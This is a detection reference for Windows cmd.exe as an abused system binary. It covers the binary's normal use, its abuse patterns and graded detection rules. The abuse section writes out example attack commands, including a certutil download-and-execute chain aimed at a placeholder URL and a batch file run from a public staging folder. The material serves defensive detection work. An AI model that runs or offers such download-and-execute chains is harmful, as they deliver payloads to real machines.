# cmd.exe

**Binary:** `C:\Windows\System32\cmd.exe`
**BSM prefix:** CMD
**ATT&CK:** T1059.003

## Intended Purpose

Cmd.exe is the Windows command interpreter. It executes commands typed interactively or passed via `/c` (execute and terminate) and `/k` (execute and remain). Batch files (.bat, .cmd) run within cmd.exe instances. Administrators use cmd.exe for scripting, automation, and invoking other system utilities. Software installers frequently spawn cmd.exe to run post-installation scripts.

Cmd.exe is architecturally an orchestrator — its purpose is to invoke other programs. It routinely spawns child processes, including other LOLBins, during normal operation. This makes child-process signals inherently ambiguous for cmd.exe. The detection strategy focuses on the nature and density of the orchestration pattern rather than the bare presence of children.

*Reference: [Microsoft Docs — cmd](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/cmd)*

## Abuse Surface

Cmd.exe is the most common command interpreter in attack chains. ATT&CK T1059.003 documents its use across hundreds of threat groups and malware families. Primary abuse patterns:

1. **LOLBin orchestration** — `cmd.exe /c certutil -urlcache -f {URL} payload.exe && payload.exe`. Chains download and execution via `/c`. The orchestrating cmd.exe invokes one or more LOLBins to stage and execute payloads.

2. **Batch-file execution from staging paths** — `cmd.exe /c C:\Users\Public\script.bat`. Executes attacker-dropped batch files from user-writable directories.

3. **Multi-stage nesting** — `cmd.exe /c cmd.exe /c cmd.exe /c ...`. Deep cmd nesting or cmd invoking multiple LOLBins in sequence, characteristic of obfuscation layers and staged execution.

*Reference: [LOLBAS — Cmd](https://lolbas-project.github.io/lolbas/Binaries/Cmd/), [ATT&CK T1059.003](https://attack.mitre.org/techniques/T1059/003/)*

## Behavioral Contrast

Cmd.exe spawning child processes is expected behavior. The divergence between legitimate and abusive use lies in three properties:

- **What the `/c` payload invokes.** Legitimate batch scripts invoke application-specific executables. Attack chains invoke LOLBins (certutil, powershell, bitsadmin) as the `/c` payload.
- **Where the batch file originates.** Legitimate batch files reside in application directories. Attack batch files reside in staging paths (see *Staging Paths* in DETECTIONS.md).
- **How many LOLBin children are spawned.** Legitimate cmd.exe instances rarely spawn three or more distinct LOLBin children. Attack chains that enumerate defenses, download payloads, and establish persistence produce clusters of LOLBin child processes.

## BSM Detections

### BN — Benign

**CMD-BN1** — No anomalous indicators. The cmd.exe instance did not invoke LOLBins via `/c`, did not execute batch files from staging paths, has no URL in its payload, and its child count is within normal bounds.

### SUS — Suspicious

**CMD-SUS1** — Three or more child processes AND at least one is a monitored LOLBin (`ChildCount >= 3` AND `HasLolbinChild`). A cmd.exe instance spawning multiple children including LOLBins suggests orchestration, but installation scripts can produce this pattern during software setup.

**CMD-SUS2** — Batch file executed from a staging path (`CmdHasBatchFromStaging`). The `/c` or `/k` payload references a `.bat` or `.cmd` file in a staging path. Legitimate post-installation scripts may reside in user-writable directories temporarily.

**CMD-SUS3** — `/c` payload directly invokes a monitored LOLBin (`CmdInvokesLolbin`). The first token after `/c` is a LOLBin name. This is the standard pattern for single-step LOLBin invocation from cmd, which also occurs in legitimate automation.

**CMD-SUS4** — URL present in cmd payload (`HasUrlInArgs`). The cmd.exe command line or batch content references an HTTP/HTTPS URL. Legitimate scripts occasionally download resources via embedded URLs.

### OOB — OutOfBound

**CMD-OOB1** — URL in command AND `/c` invokes a LOLBin. Convergence of CMD-SUS4 and CMD-SUS3. The cmd.exe instance carries a URL in its arguments and directly invokes a LOLBin. This is the download-orchestration pattern where cmd.exe coordinates a LOLBin (typically certutil or bitsadmin) to fetch a remote payload.

**CMD-OOB2** — Three or more children including LOLBins AND at least one additional behavioral signal: URL in arguments, executable file output, or script output (`ChildCount >= 3` AND `HasLolbinChild` AND one of `HasUrlInArgs`, `HasExecutableOutput`, `HasScriptOutput`). The LOLBin nesting from CMD-SUS1 is confirmed by a concurrent behavioral signal. The combination of orchestration density with payload evidence exceeds normal batch-script behavior.

### CAC — ConfirmedAttackChain

**CMD-CAC1** — Batch from staging path AND executable file output (`CmdHasBatchFromStaging` AND `HasExecutableOutput`). A batch file from a staging directory produced an executable file. The batch file was attacker-delivered (staging origin), and the execution chain produced a payload artifact (executable output). Both the delivery vector and the payload evidence are present.
